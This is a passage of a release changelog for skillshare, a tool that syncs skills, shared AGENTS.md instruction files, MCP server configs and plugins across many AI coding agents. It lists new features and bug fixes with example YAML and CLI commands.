- **Edit the instruction files of tools that get skills through universal** — Codex, Gemini CLI, Pi and other tools read skills from `~/.agents/skills`, but none of them reads `~/.agents/AGENTS.md`, so with only `universal` as a target their own files, such as `~/.codex/AGENTS.md`, had no page. Universal's **AGENTS.md** tab now has a dropdown with each of these tools that is installed and isn't a target of its own; pick one to see and edit its file. They also appear in the shared AGENTS.md list under **Extras**, so a shared file can be connected to them. Cline and the Warp Agent CLI read `~/.agents/AGENTS.md` itself, and are now shown as sharing universal's file.
  ```bash
  skillshare ui
  ```

### Bug Fixes

#### Targets

- **Removing a target no longer takes skills away from another target in the same folder** — `codex` and `universal` both write to `~/.agents/skills`. Removing one of them turned the other's synced skills into local copies that skillshare no longer managed. The folder is now left alone while another target still uses it, and `target remove` says so, including with `--dry-run`.
  ```bash
  skillshare target remove codex --dry-run
  ```

#### Upgrade

- **A skill left owned by root now says how to fix it** — an upgrade run with sudo before v0.21.10 wrote the built-in skill as root, and every later upgrade failed with only `permission denied`. The error now includes the `chown` command that gives the skills folder back to you.

## [0.21.11] - 2026-09-27

### New Features

#### Dashboard

- **More tools' instruction files are filled in** — the instruction file tab on a target page now knows the file 22 more targets read, instead of asking you for its path. For example, `universal` reads `~/.agents/AGENTS.md`, `pi` reads `~/.pi/agent/AGENTS.md`, `copilot` reads `~/.copilot/copilot-instructions.md` and `qwen` reads `~/.qwen/QWEN.md`. A file you already have at that path shows up with no setup. The full list is in [Share one AGENTS.md across your tools](https://skillshare.runkids.cc/docs/how-to/daily-tasks/sharing-instructions/).
  ```bash
  skillshare ui
  ```

### Bug Fixes

#### Dashboard

- **Reloading a page other than the first one no longer hangs** — opening or refreshing an address such as `/targets/claude` asked for the page's scripts in the wrong folder, so it stayed on its loading placeholder and the browser console showed `Failed to load module script` errors.

#### Plugins

- **Opening a plugin no longer downloads its source again** — expanding a plugin to see which other Agents can take it cloned its whole repository every time, which could take tens of seconds. Skillshare now reads the copy it reviewed when the plugin was added, and downloads the source only if that copy was changed.
- **Clearer messages while a plugin source is read** — when a source can't be reached over the network, or the repository or branch doesn't exist, the dashboard now says which, instead of a general git failure. It also says when you are offline, and when reading a source or asking an Agent's CLI is taking a while. For example, `codex plugin list` can wait on Codex's remote marketplace; Skillshare waits up to 90 seconds for each Agent.

## [0.21.10] - 2026-09-27

### New Features

#### Dashboard

- **Share one AGENTS.md across your tools** — the Extras page has a new **AGENTS.md** tab. Create a shared `AGENTS.md` and choose which targets read it. Claude has no user-level `AGENTS.md`, so it gets an `@` import in `~/.claude/CLAUDE.md` and keeps its own content; Codex, Gemini and other targets get a link in place of their file, which is backed up first. Several shared files can sit side by side, such as one for personal and one for work, and targets that follow `@` imports can use more than one. **Restore** asks first, then puts back exactly what the target had before it was attached.
  ```bash
  skillshare ui
  ```
- **Edit each tool's instruction file** — every target page has a tab named after the file that tool reads, such as **CLAUDE.md**, **GEMINI.md** or **AGENTS.md**. It shows the read order, an editor, and warnings such as Windsurf reading only the first 6,000 characters. **Convert…** moves the content of `CLAUDE.md` into `AGENTS.md` by import, rename or copy, and backs up the file first.
- **`AGENTS.md` in projects** — in project mode the tab shows whether each target reads `./AGENTS.md`, and adds a small fix for tools that only read their own file, such as `@AGENTS.md` in `CLAUDE.md`.
- **Tools skillshare doesn't know** — a custom target can say which instruction file it reads, in the **Custom target** dialog when you add it or later from the same tab. The setting is saved as `instructions` on the target:
  ```yaml
  targets:
    myagent:
      path: ~/.myagent/skills
      instructions:
        path: ~/.myagent/AGENTS.md
        import: true        # the tool follows @path lines
  ```
- **See which projects a skill reaches** — on the Skills page, the **Targets** column shows your global tools as icons, followed by a folder badge with the number of projects the skill is synced into. Before, each project repeated its tools' icons, so `claude` plus two projects showed three Claude icons. Hover to see the global tools and each project's tools, including projects the skill does not reach. The **Target** filter now groups global tools and projects, with one entry per project, and in the tree view the **Targets** row shows where the selected skill actually goes. Refs: #297.

#### Extras

- **Single-file extras** — an extra with `file` syncs one file instead of a whole folder, `as` renames it per target, and the new `import` mode writes an `@` line into the target's own file instead of replacing it. `extras list` shows `modified` when a linked target was replaced by a different file, and `extras remove` puts back what each target had before the first sync.
  ```yaml
  extras:
    - name: personal
      file: AGENTS.md
      targets:
        - path: ~/.codex
        - path: ~/.claude
          as: CLAUDE.md
          mode: import
  ```

### Bug Fixes

#### Git sync

- **A pull that fails midway no longer leaves the remote's files behind** — when git could not finish a pull, for example because a file in the source folder was owned by root, the files it had already written showed up as local changes. The dashboard then blocked the next pull and suggested committing them, which would have pushed stale content back. A failed pull now restores those files and leaves your own edits alone, and a permission failure shows the `chown` command that gives the source folder back to you.

#### Upgrade

- **Upgrading with sudo no longer leaves root-owned files in your home** — when the binary lived in a root-owned folder, `upgrade` ran entirely under sudo, so the built-in skill, dashboard assets and logs were written as root and a later `git pull` of the skills source failed with `Permission denied`. Only the binary replacement now runs with sudo.
  ```bash
  skillshare upgrade
  ```

#### MCP

- **Pi servers load again with `pi-mcp-adapter` 3.0** — the adapter stopped reading Pi's `mcp.json` and now reads `mcp-adapter.json` in the same folder, so servers synced for it were ignored. Skillshare now writes them to `~/.pi/agent/mcp-adapter.json`, `.pi/mcp-adapter.json` in a project, or `mcp-adapter.json` in a Pi account's folder. The next sync removes the entries Skillshare had written to `mcp.json` and leaves your own there. If you already renamed the file as Pi's warning suggests, Skillshare keeps managing the entries you moved. `pi-mcp-extension` still uses `mcp.json`. Refs: #298.
  ```bash
  skillshare sync mcp
  ```

## [0.21.9] - 2026-09-26

### New Features

#### Dashboard

- **Turn a whole folder or tracked repo on or off** — the **tree** view on the Skills and Agents pages now shows the folders on the left and what you selected on the right. Selecting a folder or tracked repo gives one switch that enables or disables everything inside it, and each skill is listed with its own switch. Cmd/Ctrl-click adds to the selection and Shift-click selects a range, so the same switch works on any set of skills. A disabled skill is marked with a power-off icon in place of its usual one. The divider between the two sides can be dragged. Refs: #295.
- **Targets for skills in tracked repos** — setting targets on a tracked repo, one of its subfolders or a single skill in it used to be refused. It now works, and the setting is kept outside the cloned repo, so the repo stays clean and `skillshare update` keeps it. Refs: #295.
- **Filter and group by folder** — the list and cards views have a **Folder** filter, and grouping has a **Folder** option, so skills installed into a folder can be seen one folder at a time or side by side. A tracked repo counts as one folder, and skills at the top of the source are grouped under **Root**.
  ```bash
  skillshare install ~/my-skill --into frontend
  ```
- **A shorter toolbar on the Skills and Agents pages** — the Source, Status, Target and Folder filters are now chips that show only their name until set; a set filter shows its value and a button to clear it. Grouping and sorting share one menu, and expand all / collapse all in the tree view is one button.

### Bug Fixes

#### Sync

- **Skills under a dot folder are no longer reported missing** — a source skill in a folder such as `.system/` syncs to a target entry starting with a dot, which target scans skipped. `diff`, `doctor`, `status` and the dashboard reported these synced skills as missing, and `sync` did not prune them after the source skill was deleted. Refs: #294.

#### Dashboard

- **One Agent's plugin error no longer breaks the Plugins page** — when an Agent's plugin list could not be read, for example OpenCode with both `opencode.json` and `opencode.jsonc`, the whole Plugins page failed to load. That Agent now shows its error and the other Agents work as usual. Refs: #296.
- **The dashboard server no longer risks crashing under overlapping requests** — changing a skill while another request was being handled could crash the server.

## [0.21.8] - 2026-09-25

### New Features

#### Git sync

- **See what the remote has before you push** — opening the **Git Sync** page fetches from the remote, and **Pull** shows how many commits are waiting, such as **Pull 2 commits**, so a machine that is behind finds out before a push is refused.
- **`.metadata.json` conflicts resolve themselves** — every install or update rewrites `.metadata.json`, so pulling after two machines had both installed or updated skills almost always conflicted there. `pull` now merges that file skill by skill; when both machines changed the same skill, the one installed later wins. A conflict in any other file stops the pull, undoes the merge and names the files, so the repository is never left half-merged.
  ```bash
  skillshare pull
  ```

### Bug Fixes

#### Git sync

- **Pulling after both machines committed** — once this machine and the remote each had commits the other lacked, `pull` failed with `Need to specify how to reconcile divergent branches`, in the terminal and on the **Git Sync** page, and the only way out was git in a terminal. `pull` now merges the two histories. `skillshare update` does the same for a tracked repository with local commits.
- **A refused push offers Pull** — when the remote had newer commits, **Push** on the **Git Sync** page showed git's raw `rejected` message. It now says to pull first and puts a **Pull** button next to the error.

## [0.21.7] - 2026-09-24

### New Features

#### Extras

- **Pull target edits back with `extras collect --force`** — `collect` skipped every file that already existed in source, so an edit made directly in a copy-mode target could not be brought back. With `--force`, the target's version overwrites the source file. Files whose content already matches are still skipped, and with `flatten`, a second target file with the same name is reported instead of overwriting the first.
  ```bash
  skillshare extras collect rules --force
  ```
  Refs: #291.

### Bug Fixes

#### Extras

- **Collecting from a copy-mode target keeps its files** — `extras collect`, in the terminal and in the extras list, replaced each collected file in the target with a symlink, even when the target uses `mode: copy`. Copy-mode targets now keep their files. Refs: #291.
- **`--from` finds the target however its path is written** — `extras collect --from` only matched a target written exactly as in `config.yaml`, so `/Users/me/.claude/rules` or a trailing slash did not match `~/.claude/rules`, and the target's `mode`, `flatten` and extension settings were ignored. Paths are now compared after expanding `~`. Refs: #291.

## [0.21.6] - 2026-09-23

### New Features

#### Targets

- **MCP servers on each target's page** — a target whose Agent has an MCP config file now has an **MCP** tab with one row per server: its endpoint, whether this Agent gets it, and whether a change is waiting to be synced. Clicking a row adds the server to that Agent or takes it out, saved right away. As on the MCP page, this only changes the source; **Sync all targets** then writes the MCP files of every target at once. Adding and importing servers, resolving conflicts and restoring backups stay on the MCP page. The Targets list also counts the MCP servers each Agent gets, next to its skills.
- **A project's MCP on its targets in project mode** — with `skillshare ui -p`, the tab lists the project's servers, which go to its own files such as `.mcp.json`. For Claude Code, OpenCode, Kilo Code and Pi, it also lists the switches that turn a global server off in this project.

#### Sync

- **MCP and project sync dialogs look like the Skills one** — the dialogs behind **Sync MCP** and **Sync project** show one row per target instead of one line per item, as the Skills sync dialog does. An MCP row names the project of the Agent file and the servers that change, with counts such as **1 to add** or **1 to turn off**. **Sync project** still says which MCP entry is in conflict and why. The Sync page keeps the item-by-item list.

### Bug Fixes

#### MCP connections

- **Quick clicks on Agent toggles no longer undo each other** — ticking two Agents in quick succession on the MCP page or a project's MCP tab could fail with an error and untick the first one again. Each toggle now waits until the previous one is saved.
- **Turning a server off in a project for another Agent is saved** — on the MCP page of `skillshare ui -p`, ticking an Agent on a server that is off in this project also listed the project's other Agents, including ones that cannot turn a server off, such as Cursor, so the save was refused. Only Agents that can turn a server off in a project are listed now.

## [0.21.5] - 2026-09-22

### New Features

#### Targets

- **A second account of Claude Code, Codex or Pi as its own target** — when you run an Agent with a second config folder, such as a work account started with `CLAUDE_CONFIG_DIR=~/.claude-work`, add that folder as a target and Skillshare works out where its skills and agents go. Codex (`CODEX_HOME`) and Pi (`PI_CODING_AGENT_DIR`) work the same way. In the dashboard, choose **Add target** → **Another account**; in the terminal:
  ```bash
  skillshare target add claude-work --agent claude --config-dir ~/.claude-work
  ```
  In `config.yaml` the target only records the folder:
  ```yaml
  targets:
    claude-work:
      agent: claude
      config_dir: ~/.claude-work
  ```
  Refs: #289.
- **Accounts receive MCP servers and plugins too** — an account's name works wherever an Agent's does in `mcp.targets`, a server's `targets`, `--target` and `--from`. Servers are written into the account's own file (`.claude.json`, `config.toml` or `mcp.json` in its folder), and plugins are installed with the Agent's CLI pointed at that folder, so one account can have a server or plugin the other does not. `skillshare mcp import --from claude-work` reads that account's servers. A Pi account needs `piExtension: pi-mcp-adapter`, since `pi-mcp-extension` always reads `~/.pi/agent/mcp.json`. Refs: #289.
- **Removing an account says where MCP still names it** — `skillshare target remove` and the dashboard remove the target, then warn when `mcp.targets` or a server's `targets` still lists it, since the next MCP sync would fail. Refs: #289.

#### Sync

- **Sync one part from its own page** — **Skills**, **Agents** and **MCP** each have a sync button that previews and writes only that part, and a project page has **Sync project**, which writes that project's skills, agents and MCP without touching global targets or other projects. The sync prompts after an update, uninstall or collect open the same dialog. Refs: #289.

#### MCP connections

- **Stop managing a server without touching Agent files** — removing a server always cleared its entries from the Agents on the next sync. **Stop managing** drops it from Skillshare and leaves the entries where they are, so the Agent keeps using it. It is the third choice in the dashboard's remove dialog and in the remove wizard:
  ```bash
  skillshare mcp remove context7 --keep-files
  ```
  Refs: #290.
- **Servers added to an Agent directly are pointed out** — the MCP page and each project's MCP tab say which Agent files hold servers Skillshare does not manage, and **Import** opens on that file. Refs: #290.
- **Pi adapter settings show on the server row** — **Direct tools** are listed on a line under the endpoint instead of only on hover. Other adapter settings only say that they are set. Refs: #289.

### Bug Fixes

#### MCP connections

- **Importing a project's conflict uses that project's files** — **Import from** an Agent on a project's conflict read the Agent's global file and wrote to the global source, so the project's own entry could never be taken over. Refs: #290.
- **Pi adapter settings survive unticking Pi** — unticking every Agent dropped **Direct tools** and `piOptions`, so ticking Pi again reset the adapter. Refs: #289.
- **The MCP page no longer crashes on a cold load.**

#### Dashboard

- **Skill and agent pages list their projects** — the Skills and Agents lists counted project targets, but the detail page only showed global ones. It now lists each project the skill or agent syncs to, with a link.
- **Skills and Agents sync previews match the Sync page** — they showed changes on targets that were already in sync.

#### CLI

- **Global setup errors say they are about the global config** — `skillshare ui -g` with a missing source folder said "source directory not found" and suggested `skillshare init`, which then said Skillshare was already initialized. The error now says it is the global source, names the config, and tells you to create the folder or point `sources.skills` at an existing one.

## [0.21.4] - 2026-09-22

### New Features

#### Plugins

- **Add a plugin without choosing Agents yet** — leave every Agent unticked in **Add plugin** to keep the plugin in Skillshare without installing it anywhere. Its row shows **No Agents yet**; tick an Agent there when you want it, and the install preview uses the source as it is then. In the terminal, leave out `--target`, or confirm the picker with nothing selected:
  ```bash
  skillshare plugin add ./my-plugin --no-tui    # keep it in Skillshare; choose targets later
  ```
  A plugin added this way stays managed when its last Agent is removed. `skillshare plugin remove NAME` without `--target` removes it from Skillshare.
- **Versions are easier to see** — each plugin's version is now a tag next to its name. After **Check updates**, a plugin whose source has a new version shows `1.0.0 → 1.1.0` in the list and in the preview.

#### MCP connections

- **Keep a server without sending it to any Agent** — untick every Agent in the server dialog to keep a server in Skillshare while no Agent receives it, for example to take it out of use for a while without losing its settings. The next sync removes the entries it had, and ticking an Agent brings it back. Project servers work the same way. In the terminal, use `--target none`; in `config.yaml`, an empty list:
  ```bash
  skillshare mcp edit context7 --target none    # stays in Skillshare, written to no Agent
  ```
  Refs: #289.
- **Set other `pi-mcp-adapter` fields from Skillshare** — the adapter has per-server fields that Skillshare has no setting for, such as `excludeTools` and `approveTools`. Put them under `piOptions` and they are written into the server's entry in Pi's file as given. The server dialog has a JSON box for them under **Direct tools**, which checks that the text is a JSON object before saving. In the terminal:
  ```bash
  skillshare mcp edit github --pi-options '{"excludeTools":["*emulator*"]}'
  ```
  A field removed from `piOptions` stays in Pi's file until you delete it there. Refs: #289.

#### Upgrade

- **`skillshare upgrade` shows download progress** — on a slow connection the release download can take minutes, and the spinner alone made the upgrade look stuck. In a terminal it now shows how much has been downloaded, for the CLI and for the dashboard assets:
  ```
  Downloading v0.21.4...  3.2 MB / 9.1 MB
  ```

### Bug Fixes

#### Plugins

- **Pi and OpenCode are no longer blocked by a scoped npm name** — a `package.json` named like `@owner/pkg` made both Agents show the plugin as blocked, although they install it by path.
- **Pi packages whose `package.json` has no name can be installed** — they were blocked for Pi even when another manifest named the plugin.

#### Config

- **Installing a plugin no longer reindents `config.yaml`** — saving a plugin rewrote the whole file with 4-space indentation. Every YAML file Skillshare writes, including skill and agent frontmatter and `audit-rules.yaml`, now uses 2 spaces.

#### MCP connections

- **An entry left behind by a deleted configuration can be taken over** — when the Skillshare configuration that owned an Agent's MCP entry was moved or deleted, the conflict still said the entry was managed by another configuration and named a file that is no longer there, leaving no way forward in the dashboard. Such a conflict now reports the entry as left over, and **Import from** the Agent or **Replace with source** takes it over, in the terminal and from the conflict in the dashboard. A configuration that only cannot be read, such as one on a drive that is not mounted, still counts as present. Refs: #288.
- **OpenCode project settings kept in `.opencode/` are used** — OpenCode also reads `opencode.json` and `opencode.jsonc` from a project's `.opencode/` folder. A file kept there was ignored, and sync created a second one at the project root. It is now the file Skillshare writes to; a new file is still created at the root. Refs: #289.
- **Turning a global server off in a project follows the project's Agents** — the dashboard saved the switch with every Agent the global server reaches, including Agents the project does not use, and the list went stale when the project's targets changed. The switch now stores no Agent list and applies to the Agents the project uses that have a per-project switch. The row shows those Agents as logos and says which of the project's Agents still load the server. An entry saved by an earlier version shows **Match the project** to update it. Refs: #289.
- **The Sync page says when a change only turns a server off** — a project's switch for Claude Code is kept in `~/.claude.json`, and it read like the global server being added or removed there. Such a change now says it turns the server off or back on, and names the project. A conflict on a switch offers only **Replace with source**, since importing reads the Agent's global file. Refs: #289.

#### Dashboard

- **Agent logos show on Windows machines that report the wrong type for SVG files** — a few larger logos, Antigravity among them, appeared as broken images on some Windows machines while every other logo was fine. Refs: #289.
- **Going back to the global targets asks first** — switching a project's MCP targets back to **Same as global** saved at once and dropped the project's own list.
- **Status labels and Kilo Code messages follow the dashboard language** — **enabled** on the Skills page, **In sync** on the Extras page, the Kilo Code project warning and the error for an unreadable pasted snippet stayed in English. Refs: #289.

## [0.21.3] - 2026-09-21

### New Features

#### Dashboard

- **Analyze only the skills Skillshare manages** — when a target also holds skills you added by hand, an **Only skillshare-managed** switch on the Analyze tab hides them, and the always-loaded and on-demand totals follow the switch. The dashboard remembers your choice. Local skills now show their folder name instead of an internal `synced/…` path; the full path appears on hover and in the skill's details.

### Bug Fixes

#### Plugins

- **One bad entry no longer blocks a whole marketplace** — a marketplace failed to load when one entry used an external source, pointed at a missing folder, or had an invalid or duplicate name. Such an entry is now marked in its own row with the reason, in your language, and the rest of the marketplace can be installed. When one catalog points a plugin at an external source and another at a folder inside the repository, the folder is used.
- **Claude Code plugins without `plugin.json` can be installed** — Claude Code does not require the manifest. Such a plugin is now read from its marketplace entry and its default folders, and a `SKILL.md` at the plugin root counts as its only skill. Definitions in the entry, such as `strict: false`, `skills` and `lspServers`, and its version, are carried into the install.
- **Entries that share one folder install their own skills** — when several entries in a marketplace pointed at the same folder and each listed its own `skills`, every one of them installed the same content.
- **Plugins whose marketplace name differs from their manifest install in Claude Code** — Claude Code installs such a plugin under the marketplace name, so it is no longer blocked there. Codex refuses the mismatch, so other Agents still show it as blocked.
- **Each Agent installs from its own folder** — when a marketplace ships a separate copy of a plugin for each Agent, every Agent now gets the copy made for it instead of the first one found.
- **Broken links no longer block a plugin source** — a single broken symlink anywhere in a repository, or one that pointed outside it, made every plugin in it fail. Such links are now left out of the install and listed in a warning. They are still never followed.
- **Add plugin no longer preselects a plugin that cannot be installed** — when the only plugin in a source was blocked, the dialog chose it for you.
- **Pi's version is shown** — Pi prints its version to stderr, so the plugin list showed it without one.

#### MCP connections

- **View what each Agent gets shows a spinner while it loads** — an empty dialog gave no sign whether the preview was still coming.

## [0.21.2] - 2026-09-21

### New Features

#### Projects

- **Manage many project folders from the global config** — a `projects:` key declares a folder once, with the tools used there. `sync` then treats each one as a `<project>@<tool>` target with its own mode and filters, so you no longer list every project skills folder as a custom target or run project mode in each repo.

  ```yaml
  # ~/.config/skillshare/config.yaml
  projects:
    ~/work/project01:
      targets: [claude, codex]
      skills:
        mode: copy
        include:
          - myskill-*
      agents: {}
  ```

  ```bash
  skillshare sync --dry-run   # preview
  skillshare sync
  ```

  Tools that share a project skills folder are written once. A project whose folder is missing is skipped with a warning instead of failing the sync, and `collect` and `target` leave project targets alone. Refs: #286.
- **MCP servers for many projects in one place** — `mcp.projects` lists project roots, each with its own `targets`, `servers` and `directTools`. One `sync mcp` plans the global files and every root together, and removing a root cleans up what was written there.

  ```yaml
  # ~/.config/skillshare/config.yaml
  mcp:
    projects:
      ~/work/project01:
        targets: [opencode, pi]
        servers:
          context7:                  # off in this project only
            disabled: true
  ```

  `mcp.projects` is refused in a project config. A `disabled` entry works for Claude Code, OpenCode, Kilo Code and Pi with `pi-mcp-adapter`. For Claude Code the switch is written to `~/.claude.json`, where it keeps its per-project off list, and the server definitions in that file are left as they are. Codex is refused, because a switch for a server its global config lacks stops Codex loading its config at all. Refs: #286.
- **Projects page in the dashboard** — in global mode, a Projects page lists each project with Skills, Agents and MCP tabs. Adding a project takes a folder and its targets, and an ordinary target that already points inside a project can be converted. On a project's MCP tab, every global server has a switch that turns it off for that project.

#### Install

- **Project lockfile** — project mode now writes `.skillshare/skills.lock.json` next to `config.yaml`. The config records which skills the project wants; the lockfile records the exact commit each one resolved to. Commit both, and `skillshare install -p` gives every teammate the same commit even after upstream moves on.

  ```bash
  skillshare install github.com/team/skills --all -p   # writes the lockfile
  git add .skillshare/ && git commit -m "Add team skills"

  skillshare install -p          # a teammate gets the locked commits
  skillshare update --all -p     # moves the pins forward; commit the lockfile again
  ```

  Tracked repos are pinned too and stay on their branch, so they can still be updated. `update -p` and the dashboard move a pin only for skills whose commit changed, a tracked repo with uncommitted changes is left alone, and `uninstall -p` drops the pin.
- **Pin an install to a tag or a commit** — `--branch` now accepts a tag or a commit SHA as well as a branch name. `check` resolves tags and skips the network for full SHAs, which can never move.

  ```bash
  skillshare install github.com/team/skills --branch v1.2.0 --all
  skillshare install github.com/team/skills --branch 8f14e45fceea167a5a36dedd4bea2543ce848564 --all
  ```

  `--track` is refused with a tag or a SHA, in the CLI and the dashboard, because a tracked repo needs a branch to pull. Refs: #281.
- **Gitea and CNB sources** — skills install from Gitea (gitea.com and self-hosted) and CNB (cnb.cool), including subdirectories and web URLs. Private repos use `GITEA_TOKEN` and `CNB_TOKEN`, and self-hosted instances are listed under `gitea_hosts` and `cnb_hosts` in the config, or in `SKILLSHARE_GITEA_HOSTS` and `SKILLSHARE_CNB_HOSTS`. Subdirectory installs download through each platform's contents API and fall back to a git clone. Refs: #168.

#### MCP connections

- **`directTools` for Pi** — `pi-mcp-adapter` can register a server's tools as individual Pi tools. Set it per server, as a default under `mcp`, or per project. It accepts `true`, `false`, `search`, or tool names separated by commas.

  ```bash
  skillshare mcp add docs --url https://example.com/mcp --target pi --pi-extension pi-mcp-adapter --direct-tools search --no-tui
  ```

- **Edit MCP defaults in the dashboard** — a Defaults section on the Servers tab edits `mcp.targets` and `mcp.directTools`, which could only be changed by hand before.

#### Analyze

- **`analyze` measures what each target actually loads** — a symlink target exposes the whole source folder, so skills disabled in `.skillignore` are now counted for it and flagged `disabled`. For merge and copy targets, skills you dropped into the target folder by hand are counted and flagged `local`. Token estimates charge one token per wide character, so Chinese, Japanese and Korean text is no longer undercounted by roughly four times. The CLI, the TUI, the dashboard and the sync summary now report the same numbers.

#### Targets

- **`antigravity-cli` is its own target** — the Antigravity CLI reads `~/.gemini/antigravity-cli/skills` and never the app's folder, so as an alias of `antigravity` it received skills in a folder it does not read. A path-less `antigravity-cli:` entry in the config is now valid.
- **Convert agents for a tool that reads a different format** — an `extension:` on a target's `agents` block converts each agent while it syncs, reusing the extension mechanism of extras. The new built-in `opencode-agents` turns Claude-style agents into OpenCode agents. It keeps only the fields OpenCode documents and adds `mode: subagent` when missing. It refuses agents that limit their tools (`tools`, `disallowedTools`, `permissionMode`), because dropping those would give the OpenCode agent every tool. `codex-agents` works here too and writes `.toml` files. Converted targets are never collected back into your source. The dashboard sets the extension from the target's Agents tab, and the targets list tags a target that uses one. Refs: #267, #241.

  ```yaml
  targets:
    opencode:
      agents:
        extension: opencode-agents
  ```

#### Dashboard

- **Beautify button in the config editor** — reformats `config.yaml` in the editor, keeping comments, so the result is visible and revertable before you save.
- **Expand the config editor** — an Expand button opens the same editor and assistant panel in a near-fullscreen dialog, for files too long to read in the inline row. The dialog ignores backdrop clicks and Escape, so an edit in progress is never dismissed by accident.
- **The install dialog opens on the URL tab** — installing from a known repo URL is the common path. A `?install=search` link still opens the search tab.
- **Copy the config path from the sidebar** — a copy button appears on hover next to the truncated path.
- **Analyze follows the target in the URL** — target and project pages link straight into the analysis of that target, and project targets are listed after your own with their tool icon.

#### Documentation

- **The docs site is available in four more languages** — Traditional Chinese, Simplified Chinese, Japanese and Korean, at full parity with the English docs. The README is available in the same languages.

### Bug Fixes

- **A skill installed into a group reaches the project config** — `install <git source> --into <group> -p`, and installing a config entry that has `group:`, wrote the skill's metadata into the group folder. The skill was then missing from `config.yaml`, so teammates running `install -p` did not get it. Config installs were affected in global mode too.
- **`doctor` suggests removing the right target for a discovery overlap** — it pointed at the target that owns the shared folder, such as `universal`, and removing that hides skills from every tool reading the folder. It now suggests removing the scanning target, such as `codex`. Refs: #135.
- **Overlap warnings match each tool's documentation** — the list of extra folders each tool scans covered nine targets and had drifted. Kimi no longer gets a false warning for `~/.agents/skills`, and OpenCode, Goose, Copilot, Crush, Droid, Pi, Cline, Command Code, Deep Agents, Kilo Code, OpenClaw, OpenHands and Kode now get a warning when paired with a target whose folder they also read. Refs: #135.
- **The dashboard's Update now no longer hangs waiting for a password** — when the binary lives in a root-owned folder, the upgrade waited up to ten minutes for a `sudo` prompt nobody could see. It now fails at once and names the terminal command to run. Cached credentials and `NOPASSWD` setups still upgrade. The release download also has a timeout.
- **A rejected target save in the dashboard changes nothing** — when one field was invalid, such as a malformed include pattern, fields sent in the same save were still applied in memory and written by the next successful save.
- **The Gitea token stays on the API host** — a download URL on another origin is refused and the install falls back to a git clone, so a hostile server cannot collect `GITEA_TOKEN`.

### Breaking Changes

- **The `codex`, `goose` and `openhands` targets moved to `.agents/skills`** — `~/.agents/skills` globally and `.agents/skills` in a project, because each tool now documents that location and reads its old folder only for backward compatibility. With `universal` also configured, the old default showed every skill twice. A global config stores full paths, so an existing one keeps its path and its `doctor` overlap warning. A project config stores target names only, so it follows the new default on its next `sync -p`, which also removes the links Skillshare left in the old folder; folders you made by hand there are kept. A fresh `init` sets up only `universal` for Codex. Refs: #135.

## [0.21.1] - 2026-09-20

### New Features

#### MCP connections

- **Turn off a global MCP server in one project** — a server in an Agent's global config loads in every project. In project mode, add an entry with the same name and mark it `disabled` to stop it loading in that project only. The Agent keeps the command or URL from its global entry.

  ```bash
  cd my-project
  skillshare mcp add company-docs --disabled --target claude --target opencode
  skillshare sync mcp
  ```

  ```yaml
  # .skillshare/config.yaml
  mcp:
    servers:
      company-docs:
        disabled: true
        targets: [claude, opencode]
  ```

  Works with Claude Code, OpenCode, Kilo Code, and Pi with `pi-mcp-adapter`. OpenCode, Kilo Code and Pi get a lone switch in their project file. Claude Code takes a whole entry from one scope, so Skillshare adds the name to that project's off list in `~/.claude.json`, the one the `/mcp` panel edits; a name you turned off yourself is never claimed or removed. Other clients are refused, because a lone switch would replace the server instead of turning it off. In the dashboard, open it from the project folder, choose **Add server** and pick **Off in this project**. Refs: #286.
- **Kilo Code is an MCP client** — `kilocode` joins the supported clients, in global and project scope. It uses OpenCode's format; Skillshare writes to whichever `kilo.jsonc` or `kilo.json` already exists and creates `kilo.jsonc` when there is none. Kilo ignores a project config that holds an environment reference, so `fromEnv` and `bearerToken` are refused for Kilo in project mode before anything is written. Refs: #287.
- **Claude Code local scope servers are reported** — a server added with `claude mcp add` and no `--scope` wins, whole, over one of the same name in `.mcp.json` or the user scope. In project mode the plan and the dashboard now point out such a server next to the entry it hides, with the command that removes it. The sync is not blocked.
- **Limits of each client are caught before the write** — Claude Code skips the reserved names `workspace`, `claude-in-chrome` and `computer-use`, and reads its own credentials such as `ANTHROPIC_API_KEY` as empty in a remote server's `url` and `headers`; both are now refused for Claude with a message that says what to do. The dashboard's config preview refuses the same things saving would.

#### Dashboard

- **Manual only skills are visible** — a skill with `disable-model-invocation: true` carries a **manual only** tag in the skills list, on its tile and on its detail page, matching the badge the list TUI shows after `M`. Refs: #283.
- **Add field explains each frontmatter field** — the skill editor's **Add field** menu shows what each field does under its name, instead of bare keys such as `context` and `shell`.
- **Agent icons in the MCP import picker** — the Agent dropdown in **Import from a target** shows each Agent's logo. Factory, LM Studio, Kilo Code and Claude Desktop now have their own icons.

### Bug Fixes

- **The MCP page detects Agents that have no MCP file yet** — detection looked only for the MCP file, so a fresh Claude Code install showed as not detected. An Agent's own settings folder now counts. In project mode the page listed every Agent as detected; it now lists those with a project MCP file or a global install.
- **Cline's MCP settings are found again** — Cline moved its settings to `~/.cline/data/settings/`, shared by the VS Code extension, the CLI and the SDK. Skillshare now writes there and honors `CLINE_MCP_SETTINGS_PATH`, `CLINE_DATA_DIR` and `CLINE_DIR`. The old VS Code extension path is still used while it is the only one that exists.
- **An MCP entry owned by a deleted config can be taken over** — an entry managed by a Skillshare config that was later moved or deleted stayed blocked forever as "managed by another Skillshare config". An explicit import or replace now takes it over, and the conflict names the owning file.
- **`--disabled` is refused where it does nothing** — only `mcp add` uses the flag, but the other `mcp` commands and `sync mcp` accepted it and ignored it.
- **A relative `XDG_CONFIG_HOME` is ignored for MCP paths** — as the XDG specification requires, instead of producing a path relative to the current directory.
- **Skill detail and new skill pages** — the file viewer no longer leaves a gap above it when it sticks while scrolling, and the info column beside a long `SKILL.md` stays in view.

### Breaking Changes

- **The `kilocode` skills target moved to `.kilo/skills`** — from `.kilocode/skills`, in both global and project scope, because that is the only location Kilo Code's documentation lists now. Run `skillshare sync` once to write skills to the new location.

## [0.21.0] - 2026-09-19

### New Features

#### MCP connections

- **Define an MCP server once, sync it into each Agent's own config** — a server lives in `config.yaml` (or a separate `mcp.yaml`) as a portable definition, and `sync mcp` writes it in the format each client expects: JSON, JSONC, TOML or YAML, under that client's own key. Nothing is started or proxied; Skillshare only manages the settings.

  ```bash
  skillshare mcp add                                   # guided: URL, command, or pasted JSON
  skillshare mcp add docs --url https://example.com/mcp --target claude --target cursor
  skillshare mcp import docs --from claude --sync      # adopt what an Agent already has
  skillshare sync mcp --dry-run                        # preview every file that would change
  skillshare sync mcp
  ```

